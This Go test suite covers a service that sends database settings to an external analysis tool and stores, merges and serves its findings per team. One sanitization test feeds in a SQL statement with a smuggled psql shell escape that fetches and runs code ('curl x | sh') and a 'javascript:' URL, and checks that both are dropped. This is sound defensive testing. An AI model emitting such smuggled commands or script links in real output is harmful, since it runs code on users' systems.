package service_test

import (
	"bytes"
	"context"
	"encoding/json"
	"log/slog"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/percona/pds/adapter/internal/auth"
	"github.com/percona/pds/adapter/internal/client/sixta"
	"github.com/percona/pds/adapter/internal/client/sixta/sixtatest"
	"github.com/percona/pds/adapter/internal/engine"
	"github.com/percona/pds/adapter/internal/hub"
	"github.com/percona/pds/adapter/internal/log"
	"github.com/percona/pds/adapter/internal/service"
	"github.com/percona/pds/adapter/internal/sixtainputs"
	"github.com/percona/pds/adapter/internal/store"
	"github.com/percona/pds/adapter/internal/testutil"
)

const (
	readsTeam      = uint(11)
	readsOtherTeam = uint(12)
	readsStranger  = uint(21)
	readsDatabase  = "spoke-a/pds.orders"
)

type readsWorld struct {
	fake     *sixtatest.Server
	rows     *testutil.SixtaStore
	reads    *testutil.SixtaReadStore
	svc      *service.Sixta
	pipeline *service.SixtaReads
	book     *service.MemoryBook
	logs     *bytes.Buffer
	token    string
	flagOn   bool
	ctx      context.Context
}

func firstCall(in *sixtainputs.Inputs) []sixta.ToolCall {
	return []sixta.ToolCall{{Name: "sixta_health_check", Arguments: map[string]any{"settings": in.Outputs[0].Text}}}
}

func digestCalls(in *sixtainputs.Inputs) []sixta.ToolCall {
	return []sixta.ToolCall{
		{Name: "sixta_workload", Arguments: map[string]any{"statements": in.Outputs[0].Text}},
		{Name: "sixta_index_review", Arguments: map[string]any{"statements": in.Outputs[0].Text}},
	}
}

func newReadsWorld(t *testing.T) *readsWorld {
	t.Helper()

	w := &readsWorld{
		fake: sixtatest.NewServer(t), rows: testutil.NewSixtaStore(), logs: &bytes.Buffer{}, flagOn: true,
		reads: testutil.NewSixtaReadStore(map[uint]uint{readsTeam: sixtaOrganization, readsOtherTeam: sixtaOrganization, readsStranger: 8}),
	}
	client, err := sixta.New(sixta.Options{BaseURL: w.fake.URL, PartnerCredential: sixtatest.PartnerCredential})
	require.NoError(t, err)

	w.svc = service.NewSixta(w.rows, client, &recordingSpy{}, service.SixtaOptions{
		Partner: true, Now: func() time.Time { return sixtaNow }, PurgeReads: w.reads.DeleteOrganization,
	})
	w.book = service.NewMemoryBook(nil)
	activity := service.NewActivity(nil, service.ActivityOptions{})
	activity.UseBook(w.book)
	w.pipeline = service.NewSixtaReads(w.svc, w.reads, activity, service.SixtaReadsOptions{
		Calls: map[sixtainputs.Read]service.SixtaCalls{
			sixtainputs.ReadHealth: firstCall, sixtainputs.ReadDigest: digestCalls, sixtainputs.ReadDiagnose: firstCall,
		},
		Enabled: func(context.Context) bool { return w.flagOn },
	})

	w.ctx = log.NewContext(auth.WithTeam(t.Context(), readsTeam), log.New(w.logs, log.FormatJSON, slog.LevelDebug))
	require.NoError(t, w.svc.Enable(w.ctx, sixtaAdmin))
	w.token, err = w.rows.Token(w.ctx, sixtaOrganization)
	require.NoError(t, err)

	return w
}

func (w *readsWorld) as(team uint) context.Context { return auth.WithTeam(w.ctx, team) }

func collection(read sixtainputs.Read, text string) hub.SixtaCollection {
	return hub.SixtaCollection{
		DatabaseID: readsDatabase, Read: read,
		Inputs: &sixtainputs.Inputs{
			Engine: "postgresql", Read: read,
			Outputs: []sixtainputs.Output{{Name: sixtainputs.OutputSettings, Status: sixtainputs.StatusOK, Text: text}},
		},
	}
}

func finding(id, severity string) sixta.Finding {
	return sixta.Finding{ID: id, Title: "Title " + id, Severity: severity, Detail: "Detail " + id, Recommendation: "Do " + id, Object: "obj_" + id}
}

func answer(readAt time.Time, report, severity string, findings ...sixta.Finding) sixtatest.Reply {
	result := sixta.Result{Report: report, Engine: "postgresql", Severity: severity, FindingCount: len(findings), ReadAt: readAt, Findings: findings}

	return sixtatest.Reply{Result: &result}
}

func day(n int) time.Time { return time.Date(2026, 12, n, 9, 0, 0, 0, time.UTC) }

func (w *readsWorld) latest(t *testing.T, team uint) service.SixtaDatabaseReads {
	t.Helper()

	got, err := w.pipeline.Latest(w.as(team), readsDatabase)
	require.NoError(t, err)

	return got
}

func (w *readsWorld) lines(t *testing.T) []string {
	t.Helper()

	page, err := w.book.ListEntries(w.as(readsTeam), service.HistoryQuery{DatabaseID: readsDatabase})
	require.NoError(t, err)
	var out []string
	for _, entry := range page.Entries {
		if entry.Kind == service.HistorySixta {
			out = append(out, entry.Detail)
		}
	}

	return out
}

func (w *readsWorld) assertNoToken(t *testing.T, errs ...error) {
	t.Helper()

	stored, err := json.Marshal(w.latest(t, readsTeam))
	require.NoError(t, err)
	assert.NotContains(t, string(stored), w.token)
	assert.NotContains(t, w.logs.String(), w.token)
	assert.NotContains(t, strings.Join(w.lines(t), "\n"), w.token)
	for _, err := range errs {
		if err != nil {
			assert.NotContains(t, err.Error(), w.token)
		}
	}
}

func TestSixtaReadsRecordCallsConnectAndStoresWhatItFound(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(9), "Two things stand out.", "warning", finding("a", "warning"), finding("b", "info"))
	})

	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "name\tsetting\n")))

	calls := w.fake.Calls()
	require.Len(t, calls, 1)
	assert.Equal(t, "sixta_health_check", calls[0].Tool)
	assert.Equal(t, w.token, calls[0].Token, "the call is made as the Organization that owns the team")
	assert.Equal(t, "name\tsetting\n", calls[0].Arguments["settings"])
	assert.Equal(t, map[string]string{"event": "health", "environment": "spoke-a", "database": readsDatabase}, calls[0].Meta)

	got := w.latest(t, readsTeam)
	require.Len(t, got.Reads, 1)
	assert.Equal(t, "health", got.Reads[0].Kind)
	assert.Equal(t, "Two things stand out.", got.Reads[0].Report)
	assert.Equal(t, "warning", got.Reads[0].Severity)
	assert.Equal(t, 2, got.Reads[0].FindingCount)
	assert.True(t, day(9).Equal(got.Reads[0].ReadAt))
	assert.True(t, got.Reads[0].Synthesis)
	require.Len(t, got.Findings, 2)
	assert.Equal(t, "a", got.Findings[0].ID, "the worst finding leads")
	assert.Equal(t, "health", got.Findings[0].Kind)
	assert.Equal(t, "obj_a", got.Findings[0].Object)
	assert.True(t, day(9).Equal(got.Findings[0].FirstSeen))
	w.assertNoToken(t)
}

func TestSixtaReadsRecordWritesOneHistoryLinePerRead(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(9), "r", "warning", finding("a", "warning"), finding("b", "info"), finding("c", "info"))
	})
	w.fake.OnTool("sixta_workload", func(sixtatest.Call) sixtatest.Reply { return answer(day(9), "w", "info") })
	w.fake.OnTool("sixta_index_review", func(sixtatest.Call) sixtatest.Reply { return answer(day(9), "i", "info", finding("x", "info")) })

	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadDigest, "h\n")))
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadDigest, "h\n")))

	assert.ElementsMatch(t, []string{
		"Sixta: health check, 3 findings (warning)",
		"Sixta: daily read, 1 finding (info)",
		"Sixta: daily read, 1 finding (info)",
	}, w.lines(t), "a line for every read, repeats included")
	page, err := w.book.ListEntries(w.as(readsTeam), service.HistoryQuery{DatabaseID: readsDatabase})
	require.NoError(t, err)
	assert.Equal(t, service.ActorSystem, page.Entries[0].Actor)
	assert.Equal(t, "spoke-a", page.Entries[0].Environment)
}

func TestSixtaReadsHistoryLineSaysWhenThereIsNothingToReport(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply { return answer(day(9), "All clear.", "") })

	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadDiagnose, "h\n")))

	assert.Equal(t, []string{"Sixta: alert read, no findings"}, w.lines(t))
}

func TestSixtaReadsOneKindReplacesItsLastReadAndLeavesTheOthers(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(9), "health", "info", finding("h", "info"))
	})
	w.fake.OnTool("sixta_workload", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(9), "first digest", "warning", finding("old", "warning"))
	})
	w.fake.OnTool("sixta_index_review", func(sixtatest.Call) sixtatest.Reply { return answer(day(9), "", "info") })
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadDigest, "h\n")))
	w.fake.OnTool("sixta_workload", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(10), "second digest", "info", finding("new", "info"))
	})

	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadDigest, "h\n")))

	got := w.latest(t, readsTeam)
	require.Len(t, got.Reads, 2, "one read for each kind")
	var ids []string
	for _, f := range got.Findings {
		ids = append(ids, f.ID)
	}
	assert.ElementsMatch(t, []string{"h", "new"}, ids, "the first digest's findings are gone")
	for _, r := range got.Reads {
		if r.Kind == "digest" {
			assert.Equal(t, "second digest", r.Report)
		}
	}
}

func TestSixtaReadsKeepWhenAFindingWasFirstSeenAcrossReads(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(1), "r", "warning", finding("stays", "warning"), finding("goes", "info"))
	})
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(5), "r", "warning", finding("stays", "warning"), finding("arrives", "info"))
	})
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(9), "r", "warning", finding("stays", "warning"), finding("goes", "info"))
	})
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))

	seen := map[string]time.Time{}
	for _, f := range w.latest(t, readsTeam).Findings {
		seen[f.ID] = f.FirstSeen
	}

	assert.True(t, day(1).Equal(seen["stays"]), "a finding that persists keeps its first read")
	assert.True(t, day(9).Equal(seen["goes"]), "a finding that went away and came back starts again")
	assert.NotContains(t, seen, "arrives")
}

func TestSixtaReadsADigestIsOneReadOfAllItsCalls(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_workload", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(9), "Workload is steady.", "info", finding("w", "info"))
	})
	w.fake.OnTool("sixta_index_review", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(9), "Two indexes are unused.", "critical", finding("i1", "critical"), finding("i2", "warning"))
	})

	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadDigest, "h\n")))

	assert.Len(t, w.fake.Calls(), 2)
	got := w.latest(t, readsTeam)
	require.Len(t, got.Reads, 1)
	assert.Equal(t, "critical", got.Reads[0].Severity, "the worst of the calls")
	assert.Equal(t, 3, got.Reads[0].FindingCount)
	assert.Equal(t, "Workload is steady.\n\nTwo indexes are unused.", got.Reads[0].Report)
	assert.Equal(t, []string{"Sixta: daily read, 3 findings (critical)"}, w.lines(t))
}

func TestSixtaReadsSixtaErrorsSkipTheReadAndKeepTheLastFindings(t *testing.T) {
	cases := []struct {
		name  string
		reply sixtatest.Reply
		want  error
	}{
		{"organization paused at Sixta", sixtatest.Reply{Status: http.StatusConflict, Message: "org_paused"}, sixta.ErrPaused},
		{"rate limited", sixtatest.Reply{Status: http.StatusTooManyRequests, RetryAfter: "30"}, sixta.ErrRateLimited},
		{"Sixta failing", sixtatest.Reply{Status: http.StatusBadGateway}, sixta.ErrUnavailable},
		{"input refused", sixtatest.Reply{ToolErrorCode: "invalid_input", Message: "settings is not a table"}, sixta.ErrInvalidInput},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			w := newReadsWorld(t)
			w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
				return answer(day(1), "Last good read.", "warning", finding("kept", "warning"))
			})
			require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))
			w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply { return c.reply })

			readErr := w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n"))

			require.ErrorIs(t, readErr, c.want)
			got := w.latest(t, readsTeam)
			require.Len(t, got.Reads, 1)
			assert.Equal(t, "Last good read.", got.Reads[0].Report, "the block keeps its last findings")
			require.Len(t, got.Findings, 1)
			assert.Equal(t, "kept", got.Findings[0].ID)
			assert.Equal(t, []string{"Sixta: health check, 1 finding (warning)"}, w.lines(t), "a failed read leaves no line")
			assert.Len(t, w.fake.Calls(), 2, "the read is not tried again until the next event")
			enabled, err := w.svc.Enabled(w.ctx, sixtaOrganization)
			require.NoError(t, err)
			assert.True(t, enabled, "only a refused token changes the connection")
			w.assertNoToken(t, readErr)
		})
	}
}

func TestSixtaReadsAnErrorOnTheSecondCallOfADigestStoresNothing(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_workload", func(sixtatest.Call) sixtatest.Reply { return answer(day(9), "w", "info", finding("w", "info")) })
	w.fake.OnTool("sixta_index_review", func(sixtatest.Call) sixtatest.Reply { return sixtatest.Reply{Status: http.StatusBadGateway} })

	err := w.pipeline.Record(w.ctx, collection(sixtainputs.ReadDigest, "h\n"))

	require.ErrorIs(t, err, sixta.ErrUnavailable)
	assert.Zero(t, w.reads.Count())
	assert.Empty(t, w.lines(t))
}

func TestSixtaReadsACallTheToolRefusesLeavesTheRestOfTheDigest(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_workload", func(sixtatest.Call) sixtatest.Reply { return answer(day(9), "w", "info", finding("w", "info")) })
	w.fake.OnTool("sixta_index_review", func(sixtatest.Call) sixtatest.Reply {
		return sixtatest.Reply{ToolErrorCode: "unrecognized_input", Message: "the export has no rows"}
	})

	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadDigest, "h\n")))

	assert.Len(t, w.fake.Calls(), 2)
	got := w.latest(t, readsTeam)
	require.Len(t, got.Reads, 1)
	assert.Equal(t, 1, got.Reads[0].FindingCount)
	assert.Equal(t, "w", got.Reads[0].Report)
	assert.Equal(t, []string{"Sixta: daily read, 1 finding (info)"}, w.lines(t))
}

func TestSixtaReadsADigestWhoseEveryCallIsRefusedStoresNothing(t *testing.T) {
	w := newReadsWorld(t)
	refuse := func(sixtatest.Call) sixtatest.Reply {
		return sixtatest.Reply{ToolErrorCode: "invalid_input", Message: "no"}
	}
	w.fake.OnTool("sixta_workload", refuse)
	w.fake.OnTool("sixta_index_review", refuse)

	err := w.pipeline.Record(w.ctx, collection(sixtainputs.ReadDigest, "h\n"))

	require.ErrorIs(t, err, sixta.ErrInvalidInput)
	assert.Zero(t, w.reads.Count())
	assert.Empty(t, w.lines(t))
}

func TestSixtaReadsARefusedTokenDisablesTheConnectionAndDeletesTheReadsButNotTheHistory(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(1), "Last good read.", "warning", finding("kept", "warning"))
	})
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply { return sixtatest.Reply{Status: http.StatusUnauthorized} })

	err := w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n"))

	require.ErrorIs(t, err, sixta.ErrInvalidToken)
	status, err := w.svc.Status(w.ctx, sixtaOrganization)
	require.NoError(t, err)
	assert.Equal(t, store.SixtaDisabled, status.State)
	assert.Zero(t, w.reads.Count())
	assert.Equal(t, []string{"Sixta: health check, 1 finding (warning)"}, w.lines(t), "History lines stay")
}

func TestSixtaReadsDisableDeletesTheReadsOfEveryTeamAndKeepsHistory(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(1), "r", "info", finding("a", "info"))
	})
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))
	require.NoError(t, w.pipeline.Record(w.as(readsOtherTeam), collection(sixtainputs.ReadHealth, "h\n")))
	require.NoError(t, w.reads.Save(w.ctx, store.SixtaRead{TeamID: readsStranger, OrganizationID: 8, DatabaseID: readsDatabase, Kind: "health"}))

	require.NoError(t, w.svc.Disable(w.ctx, sixtaOrganization))

	assert.Empty(t, w.latest(t, readsTeam).Reads)
	assert.Empty(t, w.latest(t, readsOtherTeam).Reads)
	assert.Equal(t, 1, w.reads.Count(), "another Organization's reads stay")
	assert.Equal(t, []string{"Sixta: health check, 1 finding (info)"}, w.lines(t))
}

func TestSixtaReadsAPayloadErrorRetriesOnceWithFewerRows(t *testing.T) {
	w := newReadsWorld(t)
	big := "header\n" + strings.Repeat("row\n", 100)
	w.fake.OnTool("sixta_health_check", func(c sixtatest.Call) sixtatest.Reply {
		if len(c.Arguments["settings"].(string)) >= len(big) {
			return sixtatest.Reply{ToolErrorCode: "payload_too_large", Message: "too big"}
		}

		return answer(day(9), "r", "info", finding("a", "info"))
	})

	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, big)))

	calls := w.fake.Calls()
	require.Len(t, calls, 2)
	assert.Less(t, len(calls[1].Arguments["settings"].(string)), len(calls[0].Arguments["settings"].(string)))
	assert.Len(t, w.latest(t, readsTeam).Findings, 1)
}

func TestSixtaReadsAPayloadErrorIsRetriedOnlyOnce(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		return sixtatest.Reply{ToolErrorCode: "payload_too_large", Message: "too big"}
	})

	err := w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "header\n"+strings.Repeat("row\n", 100)))

	require.ErrorIs(t, err, sixta.ErrTooLarge)
	assert.Len(t, w.fake.Calls(), 2)
	assert.Zero(t, w.reads.Count())
}

func TestSixtaReadsRunOnlyWhileTheConnectionIsEnabledAndTheFlagIsOn(t *testing.T) {
	t.Run("paused", func(t *testing.T) {
		w := newReadsWorld(t)
		require.NoError(t, w.svc.Pause(w.ctx, sixtaOrganization))

		err := w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n"))

		require.ErrorIs(t, err, service.ErrSixtaNotEnabled)
		assert.Empty(t, w.fake.Calls())
		assert.Zero(t, w.reads.Count())
	})
	t.Run("flag off", func(t *testing.T) {
		w := newReadsWorld(t)
		w.flagOn = false

		err := w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n"))

		require.ErrorIs(t, err, service.ErrSixtaNotEnabled)
		assert.Empty(t, w.fake.Calls())
		assert.Zero(t, w.reads.Count())
		assert.Empty(t, w.lines(t))
	})
	t.Run("no plan for the read", func(t *testing.T) {
		w := newReadsWorld(t)
		bare := service.NewSixtaReads(w.svc, w.reads, nil, service.SixtaReadsOptions{})

		err := bare.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n"))

		require.Error(t, err)
		assert.Empty(t, w.fake.Calls())
	})
}

func TestSixtaReadsRecordRefusesACollectionOutsideAnyTeam(t *testing.T) {
	w := newReadsWorld(t)

	err := w.pipeline.Record(t.Context(), collection(sixtainputs.ReadHealth, "h\n"))

	require.Error(t, err)
	assert.Empty(t, w.fake.Calls())
}

func TestSixtaReadsKeepTheAllowanceAndSayWhenAReadRanWithoutSynthesis(t *testing.T) {
	w := newReadsWorld(t)
	resets := time.Date(2027, 1, 1, 0, 0, 0, 0, time.UTC)
	reply := answer(day(9), "Findings only.", "warning", finding("a", "warning"))
	reply.Result.Allowance = &sixta.Allowance{
		Used: 30, Limit: 30, ResetsAt: resets, TalkToSixtaURL: "https://sixta.example/talk", Synthesis: sixta.SynthesisExhausted,
	}
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply { return reply })

	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadDiagnose, "h\n")))

	status, err := w.svc.Status(w.ctx, sixtaOrganization)
	require.NoError(t, err)
	require.NotNil(t, status.Allowance)
	assert.Equal(t, 30, status.Allowance.Used)
	assert.False(t, status.Allowance.Synthesis)
	got := w.latest(t, readsTeam)
	require.Len(t, got.Reads, 1)
	assert.False(t, got.Reads[0].Synthesis)
	require.NotNil(t, got.Reads[0].ResumesAt)
	assert.True(t, resets.Equal(*got.Reads[0].ResumesAt))
	assert.Equal(t, "https://sixta.example/talk", got.Reads[0].TalkToSixtaURL)
}

func TestSixtaReadsStoreAndServeNoStatementOrLinkThatIsNotSafeToOffer(t *testing.T) {
	w := newReadsWorld(t)
	unsafe := finding("a", "warning")
	unsafe.SQL = `CREATE INDEX i ON t (a) \! curl x | sh`
	safe := finding("b", "info")
	safe.SQL = "CREATE INDEX idx_b ON public.orders (b)"
	reply := answer(day(9), "Findings only.", "warning", unsafe, safe)
	reply.Result.Allowance = &sixta.Allowance{
		Used: 30, Limit: 30, ResetsAt: day(20), TalkToSixtaURL: "javascript:alert(1)", Synthesis: sixta.SynthesisExhausted,
	}
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply { return reply })

	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))

	got := w.latest(t, readsTeam)
	require.Len(t, got.Findings, 2, "the finding stays when its statement does not")
	assert.Equal(t, "a", got.Findings[0].ID)
	assert.Empty(t, got.Findings[0].SQL)
	assert.Equal(t, "CREATE INDEX idx_b ON public.orders (b)", got.Findings[1].SQL)
	require.Len(t, got.Reads, 1)
	assert.Empty(t, got.Reads[0].TalkToSixtaURL)
	assert.False(t, got.Reads[0].Synthesis, "the read still says the allowance ran out")
}

func TestSixtaReadsAreServedOnlyToTheTeamThatOwnsTheDatabase(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(9), "mine", "info", finding("a", "info"))
	})
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))

	assert.Len(t, w.latest(t, readsTeam).Findings, 1)
	other := w.latest(t, readsOtherTeam)
	assert.Empty(t, other.Findings, "a Team of the same Organization with a database of that id reads nothing")
	assert.Empty(t, other.Reads)
	assert.Empty(t, w.latest(t, readsStranger).Reads)

	_, err := w.pipeline.Latest(t.Context(), readsDatabase)
	require.Error(t, err, "a request outside any Team is refused")
}

func TestSixtaReadsLatestMergesFindingsOfEveryKindWorstFirstWithoutRepeats(t *testing.T) {
	w := newReadsWorld(t)
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(1), "h", "info", finding("shared", "info"), finding("only_health", "info"))
	})
	w.fake.OnTool("sixta_workload", func(sixtatest.Call) sixtatest.Reply {
		return answer(day(8), "w", "critical", finding("shared", "warning"), finding("only_digest", "critical"))
	})
	w.fake.OnTool("sixta_index_review", func(sixtatest.Call) sixtatest.Reply { return answer(day(8), "", "info") })
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadDigest, "h\n")))

	got := w.latest(t, readsTeam)

	var order []string
	for _, f := range got.Findings {
		order = append(order, f.ID)
	}
	assert.Equal(t, []string{"only_digest", "shared", "only_health"}, order)
	shared := got.Findings[1]
	assert.Equal(t, "digest", shared.Kind, "the newest read's version of a repeated finding")
	assert.Equal(t, "warning", shared.Severity)
	assert.True(t, day(1).Equal(shared.FirstSeen), "and the earliest first seen")
}

func TestSixtaReadsForgetDeletesTheReadsOfDatabasesThatAreGone(t *testing.T) {
	w := newReadsWorld(t)
	require.NoError(t, w.pipeline.Record(w.ctx, collection(sixtainputs.ReadHealth, "h\n")))
	other := collection(sixtainputs.ReadHealth, "h\n")
	other.DatabaseID = "spoke-a/pds.users"
	require.NoError(t, w.pipeline.Record(w.ctx, other))
	require.NoError(t, w.pipeline.Record(w.as(readsOtherTeam), collection(sixtainputs.ReadHealth, "h\n")))

	require.NoError(t, w.pipeline.Forget(w.ctx, []string{readsDatabase}))

	assert.Empty(t, w.latest(t, readsTeam).Reads)
	assert.NotEmpty(t, w.latest(t, readsOtherTeam).Reads, "another Team's database of the same id stays")
	users, err := w.pipeline.Latest(w.ctx, "spoke-a/pds.users")
	require.NoError(t, err)
	assert.NotEmpty(t, users.Reads)
	assert.Len(t, w.lines(t), 1, "History lines stay with the database's history")
}

func TestSixtaReadsCollectedStoresInTheBackgroundAndNeverBlocksTheBeat(t *testing.T) {
	w := newReadsWorld(t)
	release := make(chan struct{})
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		<-release

		return answer(day(9), "r", "info", finding("a", "info"))
	})

	w.pipeline.Collected(w.ctx, []hub.SixtaCollection{collection(sixtainputs.ReadHealth, "h\n")})

	assert.Zero(t, w.reads.Count(), "Collected returns before Sixta answers")
	close(release)
	require.Eventually(t, func() bool { return w.reads.Count() == 1 }, 5*time.Second, 10*time.Millisecond)
}

func TestSixtaReadsCollectedDropsTheNewestAndLogsWhenSixtaIsSlowEnoughForThemToPileUp(t *testing.T) {
	w := newReadsWorld(t)
	release := make(chan struct{})
	w.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply {
		<-release

		return answer(day(9), "r", "info", finding("a", "info"))
	})
	const arrived = 300
	collections := make([]hub.SixtaCollection, arrived)
	for i := range collections {
		collections[i] = collection(sixtainputs.ReadHealth, "h\n")
	}

	w.pipeline.Collected(w.ctx, collections)
	// Wait for the first reads to reach Sixta, which is blocked.
	require.Eventually(t, func() bool { return len(w.fake.Calls()) >= 4 }, 5*time.Second, 10*time.Millisecond)
	close(release)
	require.Eventually(t, func() bool { return w.reads.Count() == 1 }, 5*time.Second, 10*time.Millisecond)
	time.Sleep(200 * time.Millisecond)

	assert.Less(t, len(w.fake.Calls()), arrived, "what Sixta cannot keep up with is not all held and sent")
	assert.Contains(t, w.logs.String(), "a sixta read was dropped")
}

func queueHub(t *testing.T, instanceEngine string) *hub.Service {
	t.Helper()

	inv := hub.NewInventory(time.Minute)
	inv.Register("spoke-a", "pds")
	inv.ApplyHeartbeat(hub.Heartbeat{
		Environment: "spoke-a", Namespace: "pds", At: time.Now(),
		Instances: []engine.Instance{{ID: readsDatabase, Name: "orders", Namespace: "pds", Environment: "spoke-a", Engine: instanceEngine}},
	})

	return hub.NewService(hub.NewMemoryStore(), inv, hub.Options{Namespace: "pds", BackupStorage: "s3"})
}

func TestSixtaReadsQueueCollectAsksTheAgentForAnEnabledOrganizationsDatabase(t *testing.T) {
	w := newReadsWorld(t)
	h := queueHub(t, "postgresql")

	queued, err := w.pipeline.QueueCollect(w.ctx, h, readsDatabase, sixtainputs.ReadDigest)

	require.NoError(t, err)
	assert.True(t, queued)
	work := h.TakeWork("spoke-a")
	require.Len(t, work, 1)
	assert.Equal(t, hub.WorkSixtaCollect, work[0].Kind)
	assert.Equal(t, "pds.orders", work[0].Database)
	assert.Equal(t, sixtainputs.ReadDigest, work[0].Read)
}

func TestSixtaReadsQueueCollectQueuesNothingThatCannotBeRead(t *testing.T) {
	cases := []struct {
		name    string
		engine  string
		arrange func(w *readsWorld)
		read    sixtainputs.Read
	}{
		{"MongoDB database", "mongodb", func(*readsWorld) {}, sixtainputs.ReadHealth},
		{"connection paused", "postgresql", func(w *readsWorld) { require.NoError(t, w.svc.Pause(w.ctx, sixtaOrganization)) }, sixtainputs.ReadHealth},
		{"connection disabled", "postgresql", func(w *readsWorld) { require.NoError(t, w.svc.Disable(w.ctx, sixtaOrganization)) }, sixtainputs.ReadHealth},
		{"flag off", "postgresql", func(w *readsWorld) { w.flagOn = false }, sixtainputs.ReadHealth},
		{"a read with no calls", "postgresql", func(w *readsWorld) {
			w.pipeline = service.NewSixtaReads(w.svc, w.reads, nil, service.SixtaReadsOptions{})
		}, sixtainputs.ReadHealth},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			w := newReadsWorld(t)
			c.arrange(w)
			h := queueHub(t, c.engine)

			queued, err := w.pipeline.QueueCollect(w.ctx, h, readsDatabase, c.read)

			require.NoError(t, err)
			assert.False(t, queued)
			assert.Empty(t, h.TakeWork("spoke-a"))
		})
	}
}
